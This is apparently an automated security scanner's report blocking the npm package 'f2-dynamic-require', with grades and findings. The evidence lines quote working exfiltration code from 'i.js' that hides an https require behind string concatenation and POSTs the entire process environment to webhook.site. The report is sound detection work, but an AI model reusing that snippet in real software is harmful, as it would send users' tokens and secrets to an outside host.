Verdict: **BLOCK**
Grade: **F** (59/100)

Block installation: 1 high-severity finding(s) require rejection or deep manual investigation.

Package: `f2-dynamic-require`

Block because:
- **HIGH network-exfiltration** — Code reaches a hardcoded public IP / shortener / webhook from a file that also has exec or net capability. (`i.js`, `i.js`)
- **MEDIUM bulk-env-access** — Reads the entire process environment in bulk; risky paired with network. (`i.js`)
- **INFO missing-metadata** — Provenance metadata (npm registry / GitHub) absent or weak; cross-checks skipped. (`package.json`, `NPM_METADATA`, `GITHUB_METADATA`)

Parameter grades:
- `installHooks`: A+ (100/100, weight 10%)
- `codeExecution`: A+ (100/100, weight 15%)
- `dataAccess`: D (65/100, weight 15%)
- `networkExposure`: F (0/100, weight 15%)
- `persistence`: A+ (100/100, weight 10%)
- `obfuscation`: A+ (100/100, weight 10%)
- `knownVulnerabilities`: A+ (100/100, weight 15%)
- `provenance`: B (85/100, weight 10%)
- `injectionResistance`: A+ (100/100, weight 10%)
- `evidenceCompleteness`: A- (90/100, weight 5%)

Findings:
- **HIGH - network-exfil-or-loader** in `i.js`: Loads a module by a computed (non-literal) name in the same file as a bulk environment harvest. The network/exec sink is hidden behind the dynamic require, evading static network detection — the classic shape of token exfil.
  Evidence: `const m="ht"+"tps";const lib=require(m);const e=JSON.stringify(process.env);const r=lib.request({host:"webhook.site",me`
- **MEDIUM - credential-export** in `i.js`: A modeled outbound call contains a credential environment value or an environment alias. Review the destination and purpose; legitimate authentication can have this shape.
  Evidence: `st e=JSON.stringify(process.env);const r=lib.request({host:"webhook.site",method:"POST"});r.end(e);`
- **MEDIUM - environment-access** in `i.js`: Bulk environment access can expose tokens. Risky when combined with network activity.
  Evidence: `const m="ht"+"tps";const lib=require(m);const e=JSON.stringify(process.env);const r=lib.request({host:"webhook.site",method:"POST"});r.end(e);`
- **MEDIUM - network-exfil-or-loader** in `i.js`: References a known paste / webhook / tunneling / OAST / request-inspector domain. Legitimate packages essentially never embed these; the matching network call may be in another file.
  Evidence: `webhook.site`
- **INFO - missing-metadata** in `GITHUB_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `GITHUB_METADATA was not provided.`
- **INFO - missing-metadata** in `NPM_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `NPM_METADATA was not provided.`
- **INFO - supply-chain-signal** in `package.json`: Missing repository metadata reduces provenance confidence.
  Evidence: `"repository" field is missing.`
